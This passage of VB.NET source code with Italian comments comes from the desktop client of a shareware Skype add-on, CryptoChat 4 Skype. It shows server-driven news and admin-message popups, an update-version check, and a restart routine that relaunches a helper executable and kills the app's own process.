                        ' QUI METTIAMO IN VAR GLOBALI IL TITOLO
                        ' DELLA FINESTRA DELLE NEWS E IL LINK
                        ' PRESO DAL RECORD CORRENTE
                        '(SERVONO PER PARAMETRIZ LA FORM "NEWS"
                        '***************************************
                        TitoloPopup = _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("TitoloPopup")

                        LinkPopup = _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("LinkPopup")



                        ' LANCIA IL TIMER CHE APRIRA' LE NEWS
                        ' E NASCONDE LA FIN DI CRYPTO
                        TimerApreSoloNews.Start()




                        ' COMANDO: MessaggioAdmin()
                        '*************************
                    ElseIf ComandoRemoto = "MessaggioAdmin()" Then

                        Dim MessaggioAdmin As String = _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("MessaggioAdmin")

                        Dim TitoloPopup As String = _
                        resultDS.Tables(0).Rows(NumeroRiga).Item("TitoloPopup")

                        MsgBox( _
                        MessaggioAdmin, _
                        MsgBoxStyle.Information, _
                        TitoloPopup)



                    End If


                    'MsgBox(ComandoRemoto)


                End If


            Next




            ' mette la var a falso (abbiamo finito il primo avvio)
            ' (serve in BWCOMANDIREMOTI per non far partire 
            ' certi comandi all'avvio)
            '**********************************************
            PrimoAvvio = False


         
            ' FERMA IL BW
            '**************
            BWComandiRemoti.CancelAsync()

 


        Catch ex As Exception


            'MsgBox(ex.ToString)

            BWComandiRemoti.CancelAsync()


        End Try
        



    End Sub

 
    Private Sub TimerApreSoloNews_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerApreSoloNews.Elapsed



        Try



            ' ferma il timer
            TimerApreSoloNews.Stop()
 

            ' nasconde la fin di crypto
            'Me.Hide()

            'visualizza le news e gli da il focus
            News.Show()
            News.Focus()

 

        Catch ex As Exception


            'MsgBox(ex.ToString)

            TimerApreSoloNews.Stop()

        End Try



    End Sub

    Private Sub TimerApreCryptoENews_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerApreCryptoENews.Elapsed



        Try

            ' ferma il timer
            TimerApreCryptoENews.Stop()


            ' VISUALIZZA CRYPTO
            Me.WindowState = FormWindowState.Normal
            Me.Show()
            Me.Focus()

            ' SE IL TIMER DEL REFRESH DEI BANNER E' SPENTO, LO
            ' ACCENDE 
            If Me.TimerRefreshBanner.Enabled = False Then

                ' riparte il refresh del banner
                TimerRefreshBanner.Start()

            End If


            'visualizza le news e gli da il focus
            News.Show()
            News.Focus()



        Catch ex As Exception


            'MsgBox(ex.ToString)

            TimerApreCryptoENews.Stop()

        End Try






    End Sub

    
    Private Sub BuySharewareVersionToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles BuySharewareVersionToolStripMenuItem.Click


        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


        Catch ex As Exception

        End Try


    End Sub

    Private Sub RefreshMyCryptoIDNumberToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles RefreshMyCryptoIDNumberToolStripMenuItem.Click



         
        '**************************************************************************
        ' LANCIA LA SUB CHE CERCA ID IN LOCALE E LO METTE
        ' IN CIMA ALLA FORM
        '**************************************************************************
        CercaSerialePerRefreshTextFinestra()




        ' CODICE PERICOLOSO PER DENIAL OF SERVICE 
        '*****************************************************
        '
        ' METTERLO POI SOTTO COMBINAZIONE TASTI NASCOSTA
        '
        '***********************************************************

        '' QUI SE IL BW NON E' ATTIVO, LANCIA IL BackgroundWorkerAggiornaUsersOnLine
        '' CHE LEGGE IN LOCALE ID SE E' VUOTO E AGGIORNA GLI USERS ON LINE
        ''*************************************************************************
        'If BackgroundWorkerAggiornaUsersOnLine.IsBusy = False Then


        '    ' qui scrive in attesa di dati: poi viene aggiornato
        '    ' dal metodo asincrono BackgroundWorkerAggiornaUsersOnLine
        '    tsslUsersOnLine.Text = " CryptoChat 4 Skype Users OnLine: Waiting..."

        '    BackgroundWorkerAggiornaUsersOnLine.RunWorkerAsync()


        'End If

        



    End Sub

   
    Private Sub BWControllaVersioneSenzaMessageBox_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWControllaVersioneSenzaMessageBox.DoWork



        Try

            Me.Refresh()

            ' cursore clessidra
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor

            ' disabilita il menu check version
            ChekNewVersionToolStripMenuItem.Enabled = False

            ' e ci scrive WAIT PLEASE ...
            ChekNewVersionToolStripMenuItem.Text = "Check for New Version ... Wait, please !!!"


            ' QUI IL CODICE CHE CONTROLLA SE ESISTE NUOVA VERSIONE
            ' E SE ESISTE RIAVVIA IL PROGRAMMA PER L'AGGIONAMENTO
            '*****************************************************

            ' CHIAMA METODO WEBSERVICE CHE RESTITUISCE L'ULTIMA VERSIONE
            ' PUBBLICATA SUL SERVER
            '**************************************************
            Dim VersioneServer As String


            ' funzione che controlla se il valore di IE nel registro
            ' è cambiato: serve se ad ex un utente prima è sotto rete
            ' con proxy e poi va a casa con portatile dove non ce l'ha:
            ' il programma così riprende a funzionare in automatico
            '********************************************
            ProxyAbilitato = ControllaProxyAbilitato()



            Dim objWebServiceDLL As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

            VersioneServer = objWebServiceDLL.RestituisceUltimaVersionePubblicataAutoupgrade( _
            "D:\www\softandarts\" & Replace(locationman_PATH, "/", "\") & "autoupgradeversion.txt", _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)




            ' da il focus alla form per visualizzare il msbox
            Me.Focus()


            If VersioneServer = "ERRORE!" Then

                ' riduce a icona per dare focus a msgbox
                'Me.WindowState = FormWindowState.Minimized

                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default

                MsgBox("The Server is unreachable: please test your internet connection or try later (for send keys save it with the plane icon in toolbar and send it with default e-mail program (ex.Outlook). Thanks !", MsgBoxStyle.Critical)

                ' riabilita il menu check version
                ChekNewVersionToolStripMenuItem.Enabled = True

                ' rimette il testo di default
                ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

                ' riabilita l'hyperlink giallo
                lnkMessage.Enabled = True

                Exit Sub

            End If


            ' riduce a icona per dare focus a msgbox
            'Me.WindowState = FormWindowState.Minimized



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




            ' ANALIZZA LA VERSIONE DEL SERVER CONFRONTANDOLA CON QUELLA DEL CLIENT
            '*******************************************************************
            If My.Application.Info.Version.ToString < VersioneServer Then


                Dim msg As String
                Dim title As String
                Dim style As MsgBoxStyle
                Dim response As MsgBoxResult
                msg = "A new version of CryptoChat 4 Skype has been released (" & _
                VersioneServer & "): Do you want to install it ?"   ' Define message.
                style = MsgBoxStyle.DefaultButton2 Or _
                   MsgBoxStyle.Question Or MsgBoxStyle.YesNo
                title = "Confirm Message"   ' Define title.
                ' Display message.
                response = MsgBox(msg, style, title)


                If response = MsgBoxResult.Yes Then   ' User chose Yes.


                    ' CREA IL FILE AUTOUPGRADE.TXT NELLA DIR PROGRAMMA CHE PERMETTE DI
                    ' FARE SI CHE SUL RIAVVIO VADA A CONTROLLARE SUL SITO E FACCIA AUTOUPGRADE
                    '*************************************************************************
                    Dim DirMyDocuments As String
                    DirMyDocuments = My.Computer.FileSystem.SpecialDirectories.MyDocuments

                    Try
                        ' qui crea il file AUTOUPGRADE.TXT NELLA DIR MY DOCUMENTS....
                        '(CREATO QUI PER PROBLEMI DI SECURITY CON VERSIONI VISTA, WIN 7 E SUCCESSIVI)
                        '****************************************************************************
                        FileOpen(1, DirMyDocuments & "\autoupgrade.txt", OpenMode.Output)
                        FileClose(1)

                    Catch ex As Exception

                    End Try





                    ' QUI IL CODICE CHE LANCIA IL BLOG CON IL BROWSER PREDEFINITO
                    '************************************************************
                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/blog")


                    Catch ex As Exception

                    End Try





                    'Shell(Application.ExecutablePath, AppWinStyle.NormalFocus, False)

                    Try

                        ' blocca tutti i task separati
                        BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                        BWLoginWebServices.CancelAsync()

                        'BWCopiaServerNuoveChiavi.CancelAsync()

                        BWEsce.CancelAsync()

                    Catch ex As Exception

                    End Try


                    Me.Visible = False
                    NotifyIcon1.Visible = False


                    Try

                        'MsgBox("Esce")



                        Call Esce()


                        ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                        '*********************************************
                        m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                        m_skype = Nothing
                        userLogged = Nothing

                        AxSkypeContactList1.Dispose()

                        Try
                            Shell(Application.StartupPath & _
                            "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

                        Catch ex As Exception

                        End Try

                        ' forza il garbage collettor
                        System.GC.Collect()



                        ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                        '*********************************************
                        ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                        '*********************************************
                        Try
                            Dim processes() As System.Diagnostics.Process = _
                            System.Diagnostics.Process.GetProcessesByName( _
                            "LFCryptoChat4Skype")

                            ' ammazzo il processo
                            processes(0).Kill()

                        Catch ex As Exception
                            MsgBox(ex.ToString)
                        End Try



                    Catch ex As Exception

                        'MsgBox("errore")


                        ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                        '*********************************************
                        m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                        m_skype = Nothing
                        userLogged = Nothing

                        AxSkypeContactList1.Dispose()

                        Try
                            Shell(Application.StartupPath & _
                                "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

                        Catch ex1 As Exception

                        End Try

                        ' forza il garbage collettor
                        System.GC.Collect()

                        'End


                        ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                        '*********************************************
                        ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                        '*********************************************
                        Try
                            Dim processes() As System.Diagnostics.Process = _
                            System.Diagnostics.Process.GetProcessesByName( _
                            "LFCryptoChat4Skype")

                            ' ammazzo il processo
                            processes(0).Kill()

                        Catch ex1 As Exception
                            MsgBox(ex1.ToString)
                        End Try



                    End Try

                    'Application.Restart()


                    ' HO PREMUTO NO (NON VOGLIO AGGIORNARE)
                Else


                    ' riabilita il menu check version
                    ChekNewVersionToolStripMenuItem.Enabled = True

                    ' rimette il testo di default
                    ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

                    ' riabilita l'hyperlink giallo
                    lnkMessage.Enabled = True



                End If


                ' se non c'e' l'aggiornamento ....
            Else

                ' NON VISUALIZZA MESSAGGIO (SE NO TUTTE LE VOLTE CHE SIA RIAVVIA VIENE VISUALIZZATO)
                '**************************************************************************************
                'MsgBox("Your version of CryptoChat 4 Skype (" & _
                'My.Application.Info.Version.ToString & ") is updated !", MsgBoxStyle.Information)


                ' riabilita il menu check version
                ChekNewVersionToolStripMenuItem.Enabled = True

                ' rimette il testo di default
                ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

                ' riabilita l'hyperlink giallo
                lnkMessage.Enabled = True


            End If

        Catch ex As Exception


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default

            ' riabilita il menu check version
            ChekNewVersionToolStripMenuItem.Enabled = True

            ' rimette il testo di default
            ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

            ' riabilita l'hyperlink giallo
            lnkMessage.Enabled = True

        End Try




    End Sub
End Class
